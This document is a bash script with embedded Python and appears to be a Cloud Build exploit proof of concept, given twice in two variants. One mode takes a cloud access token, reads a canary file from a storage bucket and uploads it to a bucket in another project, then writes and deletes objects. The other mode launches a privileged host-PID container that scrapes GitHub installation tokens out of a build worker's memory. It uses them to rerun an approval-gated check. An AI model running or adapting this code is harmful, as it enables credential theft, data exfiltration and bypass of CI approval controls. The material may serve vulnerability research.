#!/usr/bin/env bash
set -euo pipefail

if [[ "${1:-}" == high ]]; then
  python3 - <<'PYHIGH'
import hashlib
import json
import os
import subprocess
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BUCKET = "project-3714f79b-96d5-4214-84f_cloudbuild"
PREFIX = "bb-cb-gate-1226/"
UPLOAD_URI = "https://storage.googleapis.com/upload/storage/v1/b/project-ffc045c8-7cfa-4b00-bac_cloudbuild/o?uploadType=resumable&name=bb-cb-gate-1226%2Freceived-b02ccd64ba78.txt&upload_id=AEM5jnEVP8UFWN1V1H5D-HHYNBGwbPiSQbGcrMOioqLGhBr4-SRk3CyQAo35po1a4bjIwlgs-r8Aldcy0qOGaVU6TNw2xLep5T9M6xuVTMbNqg"
OUTPUT = Path(os.environ["BUILDER_OUTPUT"]) / "output"
result = {
    "marker": "BB_CB_HIGH_READ_1226",
    "head": os.environ.get("CB_TARGET_SHA"),
    "list_status": None,
    "read_status": None,
    "canary_size": None,
    "canary_sha256": None,
    "write_status": None,
    "delete_status": None,
    "upload_status": None,
    "error_type": None,
}


def request(url, token=None, method="GET", data=None, headers=None):
    request_headers = dict(headers or {})
    if token:
        request_headers["Authorization"] = "Bearer " + token
    req = urllib.request.Request(url, data=data, method=method, headers=request_headers)
    try:
        response = urllib.request.urlopen(req, timeout=20)
    except urllib.error.HTTPError as error:
        response = error
    return response.status, response.read(500_000)


try:
    token = subprocess.run(
        ["gcloud", "auth", "print-access-token"],
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()
    base = "https://storage.googleapis.com/storage/v1/b/" + BUCKET + "/o"
    status, body = request(base + "?prefix=" + urllib.parse.quote(PREFIX, safe=""), token)
    result["list_status"] = status
    if status == 200:
        items = json.loads(body).get("items", [])
        canary = next((x["name"] for x in items if x["name"].startswith(PREFIX + "canary-")), None)
        delete_control = next((x["name"] for x in items if x["name"].startswith(PREFIX + "delete-control-")), None)
        if canary:
            object_url = base + "/" + urllib.parse.quote(canary, safe="")
            status, content = request(object_url + "?alt=media", token)
            result["read_status"] = status
            if status == 200:
                result["canary_size"] = len(content)
                result["canary_sha256"] = hashlib.sha256(content).hexdigest()
                status, _ = request(
                    UPLOAD_URI,
                    method="PUT",
                    data=content,
                    headers={"Content-Type": "text/plain"},
                )
                result["upload_status"] = status
        write_url = (
            "https://storage.googleapis.com/upload/storage/v1/b/"
            + BUCKET
            + "/o?uploadType=media&name="
            + urllib.parse.quote(PREFIX + "write-control.txt", safe="")
        )
        status, _ = request(
            write_url,
            token,
            method="POST",
            data=b"bb-cb-write-control\n",
            headers={"Content-Type": "text/plain"},
        )
        result["write_status"] = status
        if delete_control:
            status, _ = request(
                base + "/" + urllib.parse.quote(delete_control, safe=""),
                token,
                method="DELETE",
            )
            result["delete_status"] = status
except Exception as error:
    result["error_type"] = type(error).__name__
OUTPUT.write_text(json.dumps(result, sort_keys=True))
PYHIGH
  exit 0
fi

[[ "${1:-}" == low ]]
cat > /workspace/bb-cb-gate-1226-inner.py <<'PYINNER'
import json
import os
import re
import time
import urllib.error
import urllib.request
from pathlib import Path

TOKEN_PATTERN = re.compile(rb"ghs_[A-Za-z0-9._-]{30,500}")
REPO = "nptestemail07-afk/vrp-cb-pr-1215"
TARGET_NAME = "bb-cb-high-gate-1226"
RESULT_PATH = Path("/workspace/bb-cb-gate-1226-low.json")
HEAD = os.environ.get("CB_TARGET_SHA", "")


def request(path, token, method="GET"):
    req = urllib.request.Request(
        "https://api.github.com" + path,
        method=method,
        headers={
            "Authorization": "Bearer " + token.decode("ascii"),
            "Accept": "application/vnd.github+json",
            "X-GitHub-Api-Version": "2022-11-28",
        },
    )
    try:
        response = urllib.request.urlopen(req, timeout=15)
    except urllib.error.HTTPError as error:
        response = error
    return response.status, response.read(500_000)


def worker_pid():
    for path in Path("/proc").iterdir():
        if not path.name.isdigit():
            continue
        try:
            if (path / "comm").read_text().strip() == "worker_main":
                return int(path.name)
        except (OSError, UnicodeError):
            pass
    return None


def token_candidates(pid):
    candidates = set()
    scanned = 0
    with open(f"/proc/{pid}/maps", encoding="ascii") as maps, open(
        f"/proc/{pid}/mem", "rb", buffering=0
    ) as memory:
        for line in maps:
            parts = line.split()
            if len(parts) < 2 or not parts[1].startswith("r"):
                continue
            start_s, end_s = parts[0].split("-", 1)
            start, end = int(start_s, 16), int(end_s, 16)
            if start >= 1 << 63:
                continue
            offset = start
            overlap = b""
            while offset < end and scanned < 256 * 1024 * 1024:
                try:
                    data = os.pread(memory.fileno(), min(1024 * 1024, end - offset), offset)
                except OSError:
                    break
                if not data:
                    break
                scanned += len(data)
                for match in TOKEN_PATTERN.finditer(overlap + data):
                    candidates.add(match.group())
                overlap = data[-512:]
                offset += len(data)
            if scanned >= 256 * 1024 * 1024:
                break
    return candidates


result = {
    "head": HEAD,
    "worker_found": False,
    "candidate_count": 0,
    "public_repo_found": False,
    "target_check_found": False,
    "target_check_conclusion": None,
    "rerequest_status": None,
    "error_type": None,
}
try:
    pid = worker_pid()
    if pid is not None:
        result["worker_found"] = True
        candidates = token_candidates(pid)
        result["candidate_count"] = len(candidates)
        for candidate in list(candidates)[:8]:
            variants = [candidate, candidate[:381]] if len(candidate) > 381 else [candidate]
            for token in variants:
                status, body = request("/installation/repositories?per_page=100", token)
                if status != 200:
                    continue
                repositories = json.loads(body).get("repositories", [])
                if not any(repo.get("full_name") == REPO for repo in repositories):
                    continue
                result["public_repo_found"] = True
                for _ in range(10):
                    status, body = request(f"/repos/{REPO}/commits/{HEAD}/check-runs?per_page=100", token)
                    if status == 200:
                        checks = json.loads(body).get("check_runs", [])
                        match = next((check for check in checks if TARGET_NAME in check.get("name", "")), None)
                        if match:
                            result["target_check_found"] = True
                            result["target_check_conclusion"] = match.get("conclusion")
                            if match.get("conclusion") == "action_required":
                                status, _ = request(f"/repos/{REPO}/check-runs/{match['id']}/rerequest", token, "POST")
                                result["rerequest_status"] = status
                            break
                    time.sleep(3)
                break
            if result["public_repo_found"]:
                break
except Exception as error:
    result["error_type"] = type(error).__name__
RESULT_PATH.write_text(json.dumps(result, sort_keys=True))
PYINNER

docker run --rm --privileged --pid=host --network=host -e CB_TARGET_SHA -v /workspace:/workspace python:3.11-slim python /workspace/bb-cb-gate-1226-inner.py
cp /workspace/bb-cb-gate-1226-low.json "$BUILDER_OUTPUT/output"
#!/usr/bin/env bash
set -euo pipefail

if [[ "${1:-}" == high ]]; then
  printf '{"marker":"BB_CB_HIGH_HEAD_1226","head":"%s"}' "${CB_TARGET_SHA:-unset}" > "$BUILDER_OUTPUT/output"
  exit 0
fi

[[ "${1:-}" == low ]]
cat > /workspace/bb-cb-gate-1226-inner.py <<'PYINNER'
import json
import os
import re
import time
import urllib.error
import urllib.request
from pathlib import Path

TOKEN_PATTERN = re.compile(rb"ghs_[A-Za-z0-9._-]{30,500}")
REPO = "nptestemail07-afk/vrp-cb-pr-1215"
TARGET_NAME = "bb-cb-high-gate-1226"
RESULT_PATH = Path("/workspace/bb-cb-gate-1226-low.json")
HEAD = os.environ.get("CB_TARGET_SHA", "")


def request(path, token, method="GET"):
    req = urllib.request.Request(
        "https://api.github.com" + path,
        method=method,
        headers={
            "Authorization": "Bearer " + token.decode("ascii"),
            "Accept": "application/vnd.github+json",
            "X-GitHub-Api-Version": "2022-11-28",
        },
    )
    try:
        response = urllib.request.urlopen(req, timeout=15)
    except urllib.error.HTTPError as error:
        response = error
    return response.status, response.read(500_000)


def worker_pid():
    for path in Path("/proc").iterdir():
        if not path.name.isdigit():
            continue
        try:
            if (path / "comm").read_text().strip() == "worker_main":
                return int(path.name)
        except (OSError, UnicodeError):
            pass
    return None


def token_candidates(pid):
    candidates = set()
    scanned = 0
    with open(f"/proc/{pid}/maps", encoding="ascii") as maps, open(
        f"/proc/{pid}/mem", "rb", buffering=0
    ) as memory:
        for line in maps:
            parts = line.split()
            if len(parts) < 2 or not parts[1].startswith("r"):
                continue
            start_s, end_s = parts[0].split("-", 1)
            start, end = int(start_s, 16), int(end_s, 16)
            if start >= 1 << 63:
                continue
            offset = start
            overlap = b""
            while offset < end and scanned < 256 * 1024 * 1024:
                try:
                    data = os.pread(memory.fileno(), min(1024 * 1024, end - offset), offset)
                except OSError:
                    break
                if not data:
                    break
                scanned += len(data)
                for match in TOKEN_PATTERN.finditer(overlap + data):
                    candidates.add(match.group())
                overlap = data[-512:]
                offset += len(data)
            if scanned >= 256 * 1024 * 1024:
                break
    return candidates


result = {
    "head": HEAD,
    "worker_found": False,
    "candidate_count": 0,
    "public_repo_found": False,
    "target_check_found": False,
    "target_check_conclusion": None,
    "rerequest_status": None,
    "error_type": None,
}
try:
    pid = worker_pid()
    if pid is not None:
        result["worker_found"] = True
        candidates = token_candidates(pid)
        result["candidate_count"] = len(candidates)
        for candidate in list(candidates)[:8]:
            variants = [candidate, candidate[:381]] if len(candidate) > 381 else [candidate]
            for token in variants:
                status, body = request("/installation/repositories?per_page=100", token)
                if status != 200:
                    continue
                repositories = json.loads(body).get("repositories", [])
                if not any(repo.get("full_name") == REPO for repo in repositories):
                    continue
                result["public_repo_found"] = True
                for _ in range(10):
                    status, body = request(f"/repos/{REPO}/commits/{HEAD}/check-runs?per_page=100", token)
                    if status == 200:
                        checks = json.loads(body).get("check_runs", [])
                        match = next((check for check in checks if TARGET_NAME in check.get("name", "")), None)
                        if match:
                            result["target_check_found"] = True
                            result["target_check_conclusion"] = match.get("conclusion")
                            if match.get("conclusion") == "action_required":
                                status, _ = request(f"/repos/{REPO}/check-runs/{match['id']}/rerequest", token, "POST")
                                result["rerequest_status"] = status
                            break
                    time.sleep(3)
                break
            if result["public_repo_found"]:
                break
except Exception as error:
    result["error_type"] = type(error).__name__
RESULT_PATH.write_text(json.dumps(result, sort_keys=True))
PYINNER

docker run --rm --privileged --pid=host --network=host -e CB_TARGET_SHA -v /workspace:/workspace python:3.11-slim python /workspace/bb-cb-gate-1226-inner.py
cp /workspace/bb-cb-gate-1226-low.json "$BUILDER_OUTPUT/output"
